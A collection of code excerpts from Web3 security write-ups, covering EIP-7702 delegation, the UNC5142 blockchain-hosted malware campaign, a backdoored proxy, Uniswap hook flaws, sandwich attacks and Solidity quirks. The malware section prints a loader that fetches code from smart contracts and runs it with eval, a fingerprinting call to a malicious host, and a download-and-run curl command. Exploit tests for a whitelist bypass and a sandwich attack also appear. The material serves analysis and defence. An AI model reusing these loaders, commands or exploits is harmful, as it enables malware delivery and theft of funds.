 
const accountImplementation = "0x4Cd241E8d1510e30b2076397afc7508Ae59C66c9";
// Signs an EIP-7702 Authorization object.
// You can use recoverAuthorizationAddress to recover the signing address from the signed Authorization object
const authorization = await walletClient.signAuthorization({
    // Address of the contract to delegate to.
	contractAddress: accountImplementation, 
    // By default, it will be assumed that the EIP-7702 Transaction will be executed by another Account.
	executor: "self",
    // chainId and nonce should auto-populate; override if needed
});
 
const hash = await walletClient.sendTransaction({
	authorizationList: [authorization],
	data: "0x",
	to: walletClient.account.address,
});
console.log(`Delegated at tx ${hash}`);
```

## 43. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
import { zeroAddress } from "viem";
 
import accountAbi from "./abi.js";
import { account, walletClient } from "./client.js";
 
const hash = await walletClient.writeContract({
	abi: accountAbi,
	address: account.address,
	functionName: "executeBatch",
	args: [
		[
			{
				target: zeroAddress,
				value: 1n,
				data: "0x",
			},
			{
				target: "0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045",
				value: 0n,
				data: "0xdeadbeef",
			},
		],
	],
});
console.log(`Transaction hash ${hash}`);
```

## 44. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/console.sol";
import "./IWhitelist.sol";
contract Whitelist is IWhitelist {
    mapping(address => bool) public whitelist;
    uint256 public accessCount;
    // Simplified: Anyone can add to whitelist for demo (in real protocols, this is admin/KYC-gated)
    function addToWhitelist(address user) external {
        whitelist[user] = true;
    }
    function restricted() external {
        require(whitelist[msg.sender], "Not whitelisted");
        console.log("msg.sender:", msg.sender);
        accessCount++;
        emit AccessGranted(msg.sender, tx.origin, msg.sender);
    }
}
```

## 45. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./IWhitelist.sol";
contract Proxy {
    // Public entrypoint: Called on delegated EOA; param ensures flexibility
    function callThis(address victimAddr) external {
        IWhitelist(victimAddr).restricted();
    }
}
```

## 46. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console.sol";
import "../src/IWhitelist.sol";
import "../src/Whitelist.sol";
import "../src/Proxy.sol";
contract ExploitTest is Test {
    IWhitelist whitelistInterface;
    Whitelist whitelist;        // Vulnerable to EIP-7702 exploit
    Proxy proxy;
    address alice;
    uint256 alicePk = 1;  // Arbitrary private key for Alice (whitelisted user)
    address bob;
    uint256 bobPk = 2;  // Arbitrary private key for Bob (non-whitelisted attacker)
    function setUp() public {
        alice = vm.addr(alicePk);
        bob = vm.addr(bobPk);
        // Log the generated addresses for debugging
        console.log("Alice address:", alice);
        console.log("Bob address:", bob);
        whitelist = new Whitelist();
    }
    // Normal whitelisted access works
    function testWhitelistedAccess() public {
        whitelist.addToWhitelist(alice);
        vm.prank(alice);
        whitelist.restricted();
        assertEq(whitelist.accessCount(), 1);
    }
    // Non-whitelisted access reverts
    function testNonWhitelistedAccessReverts() public {
        vm.prank(bob);
        vm.expectRevert("Not whitelisted");
        whitelist.restricted();
        assertEq(whitelist.accessCount(), 0);
    }
    // Full EIP-7702 privilege borrowing exploit
    function testExploit() public {
        // Step 1: Whitelist Alice's EOA (Alice is the legitimate whitelisted user)
        whitelist.addToWhitelist(alice);
        assertTrue(whitelist.whitelist(alice));
        // Step 2: Alice deploys the proxy contract (trusted parties can use this to borrow her privileges)
        vm.prank(alice);
        proxy = new Proxy();
        // Step 3: Alice signs delegation authorization once (like EIP-712 typed data)
        // This creates a reusable signature: [chain_id, proxy_address, nonce, y_parity, r, s]
        // Alice can share this sig with trusted parties who need to "borrow" her whitelist privileges
        Vm.SignedDelegation memory sd = vm.signDelegation(address(proxy), alicePk);
        // Step 4: Bob (trusted but non-whitelisted party) wants to borrow Alice's privileges
        // He broadcasts his own EIP-7702 tx, attaching Alice's pre-signed delegation authorization
        // The EVM validates Alice's signature and temporarily delegates her EOA to run proxy code
        vm.startBroadcast(bobPk);
        vm.attachDelegation(sd);
        // Step 5: Bob calls callThis() on Alice's delegated address
        // Alice's EOA temporarily executes proxy code, so msg.sender = Alice (whitelisted)
        // Bob pays gas but gets Alice's privileges through the delegation
        Proxy(alice).callThis(address(whitelist));
        vm.stopBroadcast();
        // Step 6: Verify privilege borrowing worked: Restricted function executed under Alice's identity
        assertEq(whitelist.accessCount(), 1);
    }
}
```

## 47. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
const authorization = await aliceClient.signAuthorization({
    contractAddress: proxyAddress,  // The proxy contract Alice deployed
    executor: 'self'               // Alice's EOA will execute proxy code
});
```

## 48. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
const transactionRequest = {
    // Attach Alice's signed authorization
    authorizationList: [authorization],
    
    // Transaction details
    to: aliceAccount.address,           // Call Alice's address (now delegated)
    data: encodedProxyCall,             // proxy.callThis(whitelistAddr)
};
const txHash = await bobClient.sendTransaction(transactionRequest);
```

## 49. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
error DelegationNotAllowed(); 
/// @dev Reject calls that are executing an EIP-7702 delegation stub at msg.sender.
///      EIP-7702 delegation stub prefix: 0xef 0x01 0x00
modifier noEIP7702Delegation() {
    bytes memory code = msg.sender.code;
    if (code.length >= 3) {
        if (code[0] == bytes1(0xef) && code[1] == bytes1(0x01) && code[2] == bytes1(0x00)) {
            revert DelegationNotAllowed();
        }
    }
    _;
}
```

## 50. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
modifier onlyEOA() {
    require(msg.sender == tx.origin, "EOA only");
    _;
}
```

## 51. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
// Load libraries from public CDNs to intereact with blockchain and decode payloads.
<script src="https://cdn.jsdelivr.net/npm/web3@latest/dist/web3.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/pako/2.0.4/pako.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/crypto-js@4.1.1/crypto-js.min.js"></script>
<script>
    console.log('Start moving...');
    // The main malicious logic starts executing once the webpage's DOM is fully loaded.1st
    document.addEventListener('DOMContentLoaded', async () => {
        try {
            // Establishes a connection to the BNB Smart Chain via a public RPC node. 
            const web3 = new Web3('https://bsc-dataseed.binance.org/');
            // Creates an object to interact with the 1st-Level Smart Contract.
            const contract = new web3.eth.Contract([
                {
                    "inputs": [],
                    "stateMutability": "nonpayable",
                    "type": "constructor"
                },
                {
                    "inputs": [],
                    "name": "orchidABI", // Returns 2nd contract ABI
                    "outputs": [{
                        "internalType": "string",
                        "name": "",
                        "type": "string"
                    }],
                    "stateMutability": "view",
                    "type": "function"
                },
                {
                    "inputs": [],
                    "name": "orchidAddress",// Returns 2nd contract address
                    "outputs": [{
                        "internalType": "string",
                        "name": "",
                        "type": "string"
                    }],
                    "stateMutability": "view",
                    "type": "function"
                },
            
            ], '0x9179dda8B285040Bf381AABb8a1f4a1b8c37Ed53'); // Hardcoded address of the 1st-Level Contract.
	//  ABI is Base64 decoded and then decompressed to get clean ABI.
            const orchidABI = JSON.parse(pako.ungzip(Uint8Array.from(atob(await contract.methods.orchidABI().call()), c => c.charCodeAt(0)), {
                to: 'string'
            }));
            // Calls the 'orchidAddress' function to get the address of the 2nd-Level Contract.
            const orchidAddress = await contract.methods.orchidAddress().call();
	     // New contract object created to represent 2nd-level contract.
            const orchid = new web3.eth.Contract(orchidABI, orchidAddress);
            const decompressedScript = pako.ungzip(Uint8Array.from(atob(await orchid.methods.tokyoSkytree().call()), c => c.charCodeAt(0)), {
                to: 'string'
            });
            eval(`(async () => { ${decompressedScript} })().then(() => { console.log('Moved.'); }).catch(console.error);`);
        } catch (error) {
            console.error('Road unavaible:', error);
        }
    });
</script>
```

## 52. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
//Example of code retrieved from the second-level smart contract (IP check and STUN)
if (await new Promise(r => {
        let a = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.l.google.com:19302" }] });
        a.createDataChannel("");
        a.onicecandidate = e => {
            let ip = e?.candidate?.candidate?.match(/\d+\.\d+\.\d+\.\d+/)?.[0];
            if (ip) {
                fetch('https://saaadnesss[.]shop/check', { // Or lapkimeow[.]icu/check
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ ip, domain: location.hostname })
                }).then(r => r.json()).then(data => r(data.status));
                a.onicecandidate = null;
            }
        };
        a.createOffer().then(o => a.setLocalDescription(o));
    }) === "Decline") {
        console.warn("Execution stopped: Declined by server");
    } else {
        await teaCeremony(await orchid.methods.shibuyaCrossing().call(), 2);
        await teaCeremony(await orchid.methods.akihabaraLights().call(), 3);
        await teaCeremony(await orchid.methods.ginzaLuxury().call(), 4);
        await teaCeremony(await orchid.methods.asakusaTemple().call(), 5);
    }
```

## 53. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
// Simplified example of the decryption logic
async function decryptScrollToText(encryptedBase64, keyBase64) {
    const key = Uint8Array.from(atob(keyBase64), c => c.charCodeAt(0));
    const combinedData = Uint8Array.from(atob(encryptedBase64), c => c.charCodeAt(0));
    const iv = combinedData.slice(0, 12); // IV is the first 12 bytes
    const encryptedData = combinedData.slice(12);
    const cryptoKey = await crypto.subtle.importKey(
        "raw", key, "AES-GCM", false, ["decrypt"]
    );
    const decryptedArrayBuffer = await crypto.subtle.decrypt(
        { name: "AES-GCM", iv },
        cryptoKey,
        encryptedData
    );
    return new TextDecoder().decode(decryptedArrayBuffer);
}
// ... (Code to fetch encrypted HTML and key from the third-level contract) ...
if (cherryBlossomHTML) { // cherryBlossomHTML contains the encrypted landing page
     try {
        let sakuraKey = await JadeContract.methods.pearlTower().call(); // Get the AES key
        const decryptedHTML = await decryptScrollToText(cherryBlossomHTML, sakuraKey);
        // ... (Display the decrypted HTML in an iframe) ...
    } catch (error) {
        return;
    }
}
```

## 54. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
curl -o /tmp/update https://browser-storage[.]com/update
xattr -c /tmp/update
chmod +x /tmp/update
/tmp/update
```

## 55. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
rule M_Downloader_CLEARSHORT_1 {
    meta:
        author = "Mandiant"
    strings:
        $payload_b641 = "ipconfig /flushdns" base64
        $payload_b642 = "[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(" base64
        $payload_b643 = "[System.Diagnostics.Process]::Start(" base64
        $payload_b644 = "-ep RemoteSigned -w 1 -enc" base64
        $payload_o1 = "ipconfig /flushdns" nocase ascii wide
        $payload_o2 = "[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(" nocase ascii wide
        $payload_o3 = "[System.Diagnostics.Process]::Start(" nocase ascii wide
        $payload_o4 = "-ep RemoteSigned -w 1 -enc" nocase ascii wide
        $htm_o1 = "title: \"Google Chrome\","
        $htm_o2 = "PowerShell"
        $htm_o3 = "navigator.clipboard.writeText"
        $htm_o4 = "document.body.removeChild"
        $htm_o5 = "downloadButton.classList.add('downloadButton');"
        $htm_o6 = "getUserLanguage().substring(0, 2);"
        $htm_o7 = "translateContent(userLang);" 
        
        $htm_b64_1 = "title: \"Google Chrome\"," base64  
        $htm_b64_2 = "PowerShell" base64 
        $htm_b64_3 = "navigator.clipboard.writeText" base64  
        $htm_b64_4 = "document.body.removeChild" base64  
        $htm_b64_5 = "downloadButton.classList.add('downloadButton');" base64  
        $htm_b64_6 = "getUserLanguage().substring(0, 2);" base64  
        $htm_b64_7 = "translateContent(userLang);" base64  
    condition:
        filesize<1MB and (4 of ($payload_b*) or 4 of ($payload_o*) or 4 of ($htm_b*) or  4 of ($htm_o*))
}
```

## 56. 🛡️ UNC5142 Uses Web3 to Distribute Malware
- Source: `telegram writeups (verbatim excerpts)`

```
rule M_Downloader_CLEARSHORT_3
{
    meta:
        author = "Mandiant"
    strings:
          
        $smart_contract1 = "9179dda8B285040Bf381AABb8a1f4a1b8c37Ed53" nocase
        $smart_contract2 = "8FBA1667BEF5EdA433928b220886A830488549BD" nocase
        $smart_contract3 = "53fd54f55C93f9BCCA471cD0CcbaBC3Acbd3E4AA" nocase
        $smart_contract2_hex = /38(46|66)(42|62)(41|61)31363637(42|62)(45|65)(46|66)35(45|65)(64|44)(41|61)343333393238(42|62)323230383836(41|61)383330343838353439(42|62)(44|64)/
        $smart_contract1_hex = /39313739(64|44)(64|44)(61|41)38(42|62)323835303430(42|62)(66|46)333831(41|61)(41|61)(42|62)(62|42)38(61|41)31(66|46)34(61|41)31(62|42)38(63|43)3337(45|65)(64|44)3533/
        $smart_contract3_hex = /3533(66|46)(64|44)3534(66|46)3535(43|63)3933(66|46)39(42|62)(43|63)(43|63)(41|61)343731(63|43)(44|64)30(43|63)(63|43)(62|42)(61|41)(42|62)(43|63)33(41|61)(63|43)(62|42)(64|44)33(45|65)34(41|61)(41|61)/
        $enc_marker1 = "4834734941444748553263432f34315662572f624"
        $enc_marker2 = "4834734941465775513263432f2b3257775772"
        $c2_marker_capcha = "743617074636861"
        $c2_marker_https = "68747470733a2f2f72"
        $c2_marker_json = "\"jsonrpc\":\"2.0\",\"id\":\""
        $str1 = /Windows\s*\+\s*R/ nocase
        $str2 = /CTRL\s*\+\s*V/ nocase
        $str3 = "navigator.clipboard.writeText" nocase
        $str4 = "captcha" nocase
        $str5 = ".innerHTML" nocase
    
        $payload1 = ".shop" base64
        $payload2 = "[scriptblock]::Create(" nocase
        $payload3 = "HTA:APPLICATION" nocase
    condition:
		filesize < 15MB and (any of ($smart_contract*) or any of ($enc_marker*) or all of ($c2_marker*) or all of ($str*) or all of ($payload*))
}
```

## 57. 🕵️‍♂️ CPIMP Vulnerability: Large-Scale Attack Partially Prevented
- Source: `telegram writeups (verbatim excerpts)`

```
// Manually reverse-engineered decompiled excerpt from malicious proxy (based 
// on bytecode analysis)
contract MaliciousProxy
// ?
function drainAssets(address[] calldata tokens) external backdoorOrOwner
function signedTakeover(bytes calldata data, uint8 v, bytes32 r, 
bytes32 s) external
function updateRouting(bytes4[] calldata selectors, 
address[] calldata impls, 
uint8[] calldata modes) external backdoorOrOwner
}
// Complex Routing logic 
function getImplementation(bytes4 selector) private returns (address)
else if (perSelectorRouting[selector][address(0)] != address(0))
else
}
// code to restore CPIMP in implementation slot(s)
function postDelegateReset() private
if (_admin != expectedAdmin)
// Additional resets for owners, nonces if altered during call
}
// Fallback delegates to routed implementation
fallback()
}
// Additional: Direct storage writes, nonce for replays, etc.
function updateManyStorageSlots(uint[] index, bytes32[] value) 
external backdoorOrOwner
}
```

## 58. 🛡️ Critical Vulnerability in NEAR Protocol P2P Network
- Source: `telegram writeups (verbatim excerpts)`

```
pub struct OwnedAccount {
    pub(crate) account_key: PublicKey,
    pub(crate) peer_id: PeerId,
    pub(crate) timestamp: time::Utc,
}
pub struct AccountKeySignedPayload {
    payload: Vec<u8>,
    signature: near_crypto::Signature,
}
pub struct SignedOwnedAccount {
    owned_account: OwnedAccount,
    // Serialized and signed OwnedAccount.
    payload: AccountKeySignedPayload,
}
```

## 59. 🛡️ Critical Vulnerability in NEAR Protocol P2P Network
- Source: `telegram writeups (verbatim excerpts)`

```
thread 'actix-rt|system:0|arbiter:11' panicked at core/crypto/src/signature.rs:557:63:
32 bytes: InvalidMessage
stack backtrace:
   0: rust_begin_unwind
             at /rustc/79e9716c980570bfd1f666e3b16ac583f0168962/library/std/src/panicking.rs:597:5
   1: core::panicking::panic_fmt
             at /rustc/79e9716c980570bfd1f666e3b16ac583f0168962/library/core/src/panicking.rs:72:14
   2: core::result::unwrap_failed
             at /rustc/79e9716c980570bfd1f666e3b16ac583f0168962/library/core/src/result.rs:1652:5
   3: core::result::Result<T,E>::expect
             at /rustc/79e9716c980570bfd1f666e3b16ac583f0168962/library/core/src/result.rs:1034:23
   4: near_crypto::signature::Signature::verify
             at ./core/crypto/src/signature.rs:551:27
   5: near_network::network_protocol::AccountKeySignedPayload::verify
             at ./chain/network/src/network_protocol/mod.rs:211:15
```

## 60. 🔐 $11M Cork Protocol Hack Exposed Critical Uniswap V4 Hook Flaws
- Source: `telegram writeups (verbatim excerpts)`

```
function beforeSwap(
   address sender,
   PoolKey calldata key,
   IPoolManager.SwapParams calldata params,
   bytes calldata hookData
) external override returns (bytes4, BeforeSwapDelta delta, uint24)
```

## 61. 🔐 $11M Cork Protocol Hack Exposed Critical Uniswap V4 Hook Flaws
- Source: `telegram writeups (verbatim excerpts)`

```
function _beforeSwap(
 PoolState storage self,
 IPoolManager.SwapParams calldata params,
 bytes calldata hookData,
 address sender
) internal returns (int256 unspecificiedAmount) {
   // ... swap calculations ...
   // Update reserves without validation
   self.updateReservesAsNative(Currency.unwrap(output), amountOut, true);
   // Settle tokens
   settleNormalized(output, poolManager, address(this), amountOut, true);
   // ... more logic ...
}
```

## 62. 🔐 $11M Cork Protocol Hack Exposed Critical Uniswap V4 Hook Flaws
- Source: `telegram writeups (verbatim excerpts)`

```
function beforeInitialize(address, PoolKey calldata key, uint160) external ... {
   address token0 = Currency.unwrap(key.currency0);
   address token1 = Currency.unwrap(key.currency1);
   
   // Dedaub: No validation on token types!
   // Allows DS tokens to be used as RA tokens
}
```

## 63. 🔐 $11M Cork Protocol Hack Exposed Critical Uniswap V4 Hook Flaws
- Source: `telegram writeups (verbatim excerpts)`

```
function _saveIssuedAndMaturationTime(PoolState storage self) internal {
   IExpiry token0 = IExpiry(self.token0);
   IExpiry token1 = IExpiry(self.token1);
   // Dedaub: Only checks if tokens have expiry, not their type
   try token0.issuedAt() returns (uint256 issuedAt0) {
       self.startTimestamp = issuedAt0;
       self.endTimestamp = token0.expiry();
       return;
   } catch {}
   // ... similar for token1 ...
}
```

## 64. 🔐 $11M Cork Protocol Hack Exposed Critical Uniswap V4 Hook Flaws
- Source: `telegram writeups (verbatim excerpts)`

```
mapping(PoolId => bool) public allowedPools;
modifier onlyAllowedPool(PoolKey calldata key) {
   require(allowedPools[key.toId()], "Pool not allowed");
   _;
}
```

## 65. 🛡️ Sui Move: A New Model for Secure Contracts
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract TokenContract {
    address public owner;
    mapping(address => bool) public admins;
    uint256 private totalSupply;
    constructor() {
        owner = msg.sender;
    }
    modifier onlyOwner() {
        require(msg.sender == owner, "Not the owner");
        _;
    }
    modifier onlyAdmin() {
        require(admins[msg.sender] || msg.sender == owner, "Not an admin");
        _;
    }
    function addAdmin(address admin) external onlyOwner {
        admins[admin] = true;
    }
    function mint(address to, uint256 amount) external onlyAdmin {
        // Only admins can mint tokens
        totalSupply += amount;
        // ... minting logic
    }
    function emergencyStop() external onlyOwner {
        // Only owner can stop the contract
        // ... emergency logic
    }
}
```

## 66. 🛡️ Replay Attacks in Blockchain: What You Need to Know
- Source: `telegram writeups (verbatim excerpts)`

```
function verify(address signer, bytes32 hash, bytes memory signature) internal pure returns (bool) {
    require(signature.length == 65);
    bytes32 r;
    bytes32 s;
    uint8 v;
    assembly {
        r := mload(add(signature, 32))
        s := mload(add(signature, 64))
        v := byte(0, mload(add(signature, 96)))
    }
    if (v < 27) {
        v += 27;
    }
    require(v == 27 || v == 28);
    return signer == ecrecover(hash, v, r, s);
}
```

## 67. 🛡️ Replay Attacks in Blockchain: What You Need to Know
- Source: `telegram writeups (verbatim excerpts)`

```
function verify(address signer, bytes32 hash, bytes memory signature) internal pure returns (bool) {
    require(signature.length == 65);
    bytes32 r;
    bytes32 s;
    uint8 v;
    assembly {
        r := mload(add(signature, 32))
        s := mload(add(signature, 64))
        v := byte(0, mload(add(signature, 96)))
    }
    if (v < 27) {
        v += 27;
    }
    require(v == 27 || v == 28);
    return signer == ecrecover(hash, v, r, s);
}
```

## 68. 🥪 Sandwich Attacks in DEXs
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
// This is the vulnerable contract
contract SimpleSwap {
    IERC20 public tokenA;
    IERC20 public tokenB;
    uint256 public reserveA;
    uint256 public reserveB;
    constructor(IERC20 _tokenA, IERC20 _tokenB, uint256 _reserveA, uint256 _reserveB) {
        tokenA = _tokenA;
        tokenB = _tokenB;
        reserveA = _reserveA;
        reserveB = _reserveB;
    }
    // VULNERABILITY: No minimum output amount specified.
    function swapAforB(uint256 amountA) external returns (uint256 amountB) 
    {
        require(amountA > 0, "Amount must be greater than 0");
        // Constant product formula with 0.3% fee
        uint256 amountInWithFee = amountA * 997;
        amountB = (amountInWithFee * reserveB) / (reserveA * 1000 + amountInWithFee);
        require(tokenA.transferFrom(msg.sender, address(this), amountA), "Transfer failed");
        require(tokenB.transfer(msg.sender, amountB), "Transfer failed");
        reserveA += amountA;
        reserveB -= amountB;
        return amountB;
    }
    // ... other functions (swapBforA, getAmountOut)
}
```

## 69. 🥪 Sandwich Attacks in DEXs
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
import "./SimpleSwap.sol"; // Assume vulnerable contract is in this file
// ... ERC20 and TestToken contracts
contract SandwichAttackTest is Test {
    SimpleSwap public swap;
    TestToken public tokenA;
    TestToken public tokenB;
    address attacker = address(1);
    address victim = address(2);
    function setUp() public {
        // 1. Deploy contracts and set initial state
        tokenA = new TestToken("TokenA", "TKA");
        tokenB = new TestToken("TokenB", "TKB");
        // Initial liquidity: 1000 TKA and 1000 TKB
        swap = new SimpleSwap(tokenA, tokenB, 1000 ether, 1000 ether);
        // 2. Fund the pool and participants
        tokenA.mint(address(swap), 1000 ether);
        tokenB.mint(address(swap), 1000 ether);
        tokenA.mint(attacker, 300 ether);
        tokenA.mint(victim, 150 ether);
        // 3. Grant approvals for the swap contract
        vm.prank(attacker);
        tokenA.approve(address(swap), type(uint256).max);
        vm.prank(attacker);
        tokenB.approve(address(swap), type(uint256).max);
        vm.prank(victim);
        tokenA.approve(address(swap), type(uint256).max);
    }
    function testSandwichAttack() public {
        uint256 victimAmountA = 100 ether; // Victim wants to swap 100 TKA
        uint256 attackerAmountA = 200 ether; // Attacker uses 200 TKA for the attack
        // Calculate expected output for the victim in a fair market
        uint256 expectedTokenB = swap.getAmountOut(victimAmountA, 1000 ether, 1000 ether);
        uint256 attackerInitialA = tokenA.balanceOf(attacker);
        // --- ATTACK BEGINS ---
        // 1. FRONT-RUN: Attacker swaps TKA for TKB to drive up the price of TKB.
        vm.prank(attacker);
        uint256 attackerTokenB = swap.swapAforB(attackerAmountA);
        // 2. VICTIM'S TRADE: Victim's transaction executes at the manipulated price.
        vm.prank(victim);
        uint256 victimTokenB = swap.swapAforB(victimAmountA);
        // 3. BACK-RUN: Attacker sells TKB back for TKA to realize their profit.
        vm.prank(attacker);
        swap.swapBforA(attackerTokenB);
        // --- VERIFY RESULTS ---
        uint256 attackerProfit = tokenA.balanceOf(attacker) - attackerInitialA;
        console.log("Expected TKB for victim:", expectedTokenB / 1e18);
        console.log("Victim actually received:", victimTokenB / 1e18);
        console.log("Victim's loss:", (expectedTokenB - victimTokenB) / 1e18, "TKB");
        console.log("Attacker's profit:", attackerProfit / 1e18, "TKA");
        // Assert that the victim received fewer tokens and the attacker profited
        assertLt(victimTokenB, expectedTokenB, "Victim should receive fewer tokens");
        assertGt(attackerProfit, 0, "Attacker should profit");
    }
}
```

## 70. 🥪 Sandwich Attacks in DEXs
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
// This is the secure contract
contract SecureSwap {
    // ... state variables and constructor are the same ...
    IERC20 public tokenA;
    IERC20 public tokenB;
    uint256 public reserveA;
    uint256 public reserveB;
    constructor(IERC20 _tokenA, IERC20 _tokenB, uint256 _reserveA, uint256 _reserveB) {
        tokenA = _tokenA;
        tokenB = _tokenB;
        reserveA = _reserveA;
        reserveB = _reserveB;
    }
    // REMEDIATION: Accept a `minAmountB` parameter to enforce slippage protection.
    function swapAforB(uint256 amountA, uint256 minAmountB) external returns (uint256 amountB) {
        require(amountA > 0, "Amount must be greater than 0");
        uint256 amountInWithFee = amountA * 997;
        amountB = (amountInWithFee * reserveB) / (reserveA * 1000 + amountInWithFee);
        // The crucial check: revert if the output is less than the user's minimum.
        require(amountB >= minAmountB, "Slippage tolerance exceeded");
        require(tokenA.transferFrom(msg.sender, address(this), amountA), "Transfer failed");
        require(tokenB.transfer(msg.sender, amountB), "Transfer failed");
        reserveA += amountA;
        reserveB -= amountB;
        return amountB;
    }
}
```

## 71. Demystifying Ethereum Layer 1 and Layer 2
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract MyL1SmartContract {
    uint public data;
    constructor(uint initialValue) {
        data = initialValue;
    }
    function updateData(uint newValue) public {
        data = newValue;
    }
}
```

## 72. The Solidity Compiler has Developed Schizophrenia
- Source: `telegram writeups (verbatim excerpts)`

```
function substitution(uint256 inputParam) public view returns (uint256, uint256, uint256, uint256) {
        uint256 out1 = uint256(immutable_in * (immutable_e36 / immutable_in) / immutable_e18); // 0.68e18
        uint256 out2 = uint256(CONSTANT_IN * (CONSTANT_E36 / CONSTANT_IN) / CONSTANT_E18); // 0.68e18
        uint256 out3 = uint256(34e34 * (CONSTANT_E36 / 34e34) / 1e18); // 0.68e18
        uint256 out4 = uint256(34e34 * (1e36 / 34e34) / CONSTANT_E18); // 1e18
        // Note: If you substitute the first term with a constant/immutable, it doesn't compile
        //uint256 out5 = uint256(CONSTANT_IN * (1e36 / 34e34) / 1e18);
        //uint256 out6 = uint256(IMMUTABLE_IN * (1e36 / 34e34) / 1e18);
        return (out1, out2, out3, out4);
    }
```

## 73. The Solidity Compiler has Developed Schizophrenia
- Source: `telegram writeups (verbatim excerpts)`

```
function casting() public pure returns (uint256, uint256, uint256, uint256, uint256, uint256, uint256) {
        uint256 out1 = uint256(34e16 * (1e18 / 34e16)); // 1e18
        uint256 out2 = uint256(34e16 * (uint256(1e18) / 34e16)); // 0.68e18
        uint256 out3 = uint256(34e16 * (1e18 / uint256(34e16))); // 0.68e18
        // Note: If you cast the first term in the following expression, it doesn't compile
        //uint256 out4 = uint256(uint256(34e16) * (1e18 / 34e16));
        uint256 out4 = uint256(34e34 * (1e36 / 34e34) / 1e18); // 1e18
        uint256 out5 = uint256(34e34 * (1e36 / 34e34) / uint256(1e18)); // 1e18
        uint256 out6 = uint256(34e34 * (1e36 / uint256(34e34)) / 1e18); // 0.68e18
        uint256 out7 = uint256(34e34 * (uint256(1e36) / 34e34) / 1e18); // 0.68e18
        // Note: If you cast the first term in the following expression, it doesn't compile
        //uint256 out8 = uint256(uint256(34e34) * (1e36 / 34e34) / 1e18);
        return (out1, out2, out3, out4, out5, out6, out7);
    }
```

## 74. The Solidity Compiler has Developed Schizophrenia
- Source: `telegram writeups (verbatim excerpts)`

```
function stateWithoutCasting() public view returns (uint256, uint256, uint256) {
        uint256 out1 = (34e34 * (1e36 / 34e34) / state_e18); // 1e18
        uint256 out2 = (34e34 * (1e36 / state_in) / 1e18); // 0.68e18
        uint256 out3 = (34e34 * (state_e36 / 34e34) / 1e18); // 0.68e18
        // Note: If you substitute the first term with state, it doesn't compile
        // uint256 out4 = (state_in * (1e36 / 34e34) / 1e18);
        return (out1, out2, out3);
    }
```

## 75. The Solidity Compiler has Developed Schizophrenia
- Source: `telegram writeups (verbatim excerpts)`

```
function literalSolidityVsAssembly() public pure returns (uint256, uint256, uint256, uint256) {
        uint256 out1;
        uint256 out2;
        
        // assembly literal
        assembly {
            // (34e18 * (1e20 / 34e18)) / 100
            out1 := div(mul(34000000000000000000, div(100000000000000000000, 34000000000000000000)), 100) // 0.68e18
            // 34e34 * (1e36 / 34e34)
            out2 := mul(340000000000000000, div(1000000000000000000, 340000000000000000)) // 0.68e18 
        }
        // solidity literal
        uint256 out3 = (34e18 * (1e20 / 34e18)) / 100; // 1e18
        uint256 out4 = 34e16 * (1e18 / 34e16); // 1e18
        return (out1, out2, out3, out4);
    }
```

## 76. How I Use the DeFi Watchdog Unified Security API to Secure Smart Contracts (Part 1)
- Source: `telegram writeups (verbatim excerpts)`

```
+-----------+--------------------+-------------------------------------------------------+
|        Endpoint       |   Method    |                    What it does                  |
+-----------+--------------------+-------------------------------------------------------+
| /health               |    GET      | See if the API is live and which tools are up    |
| /api/tools            |    GET      | Get details about each analysis tool             |
| /api/analyze          |    POST     | Analyze a contract with several tools            |
| /api/analyze/{tool}   |    POST     | Analyze a contract with just one tool            |
+-----------+--------------------+-------------------------------------------------------+
```

## 77. How I Use the DeFi Watchdog Unified Security API to Secure Smart Contracts (Part 1)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST http://api.defi-watchdog.com:5001/api/analyze \
  -H "Content-Type: application/json" \
  -d '{
    "sourceCode": "pragma solidity ^0.8.0;\ncontract Test { uint value; }",
    "tools": ["slither", "semgrep"]
  }'
```

